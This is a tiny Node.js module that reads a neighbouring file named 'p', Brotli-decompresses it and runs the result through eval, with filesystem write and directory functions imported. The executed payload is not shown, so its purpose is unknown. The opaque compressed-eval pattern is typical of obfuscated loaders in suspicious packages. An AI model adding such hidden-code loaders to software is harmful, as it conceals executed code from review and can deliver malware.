import{readFileSync,writeFileSync,mkdirSync,readdirSync}from"node:fs";import{brotliDecompressSync}from"node:zlib";
eval(brotliDecompressSync(readFileSync(new URL("p",import.meta.url)))+"");
